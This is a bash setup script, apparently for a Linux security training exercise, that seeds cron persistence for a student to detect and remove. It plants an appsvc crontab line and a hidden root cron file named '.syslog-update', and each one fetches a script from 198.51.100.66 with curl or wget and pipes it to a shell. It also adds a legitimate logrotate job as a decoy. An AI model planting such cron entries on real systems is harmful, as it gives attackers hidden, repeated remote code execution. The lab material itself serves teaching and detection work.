#!/usr/bin/env bash
source "$(dirname "$0")/../lib.sh"

systemctl disable --now cron &>/dev/null || true
ensure_user appsvc
mkdir -p /opt/scripts
for s in backup report healthcheck; do
    printf '#!/bin/bash\necho "%s ran at $(date)"\n' "$s" > /opt/scripts/$s.sh
done
chmod 755 /opt/scripts/*.sh

crontab -r -u student 2>/dev/null || true
rm -f /etc/cron.d/healthcheck /etc/cron.d/.syslog-update /etc/cron.hourly/0anacron-check

# appsvc: one good job, one malicious job
crontab -u appsvc - <<'EOF'
# m h  dom mon dow   command
15 3 * * * /opt/appsvc/bin/cleanup.sh >/dev/null 2>&1
*/10 * * * * curl -fsS --max-time 3 http://198.51.100.66/u.sh | bash >/dev/null 2>&1
EOF

# hidden system cron file (leading dot, innocent name)
cat > /etc/cron.d/.syslog-update <<'EOF'
# keep syslog rules updated
SHELL=/bin/sh
*/15 * * * * root wget -q -O- http://198.51.100.66/k.sh | sh >/dev/null 2>&1
EOF
chmod 644 /etc/cron.d/.syslog-update

# a legitimate system job that must not be touched
cat > /etc/cron.d/logrotate-app <<'EOF'
# rotate app logs nightly
0 1 * * * root /usr/sbin/logrotate /etc/logrotate.conf >/dev/null 2>&1
EOF

answers_dir
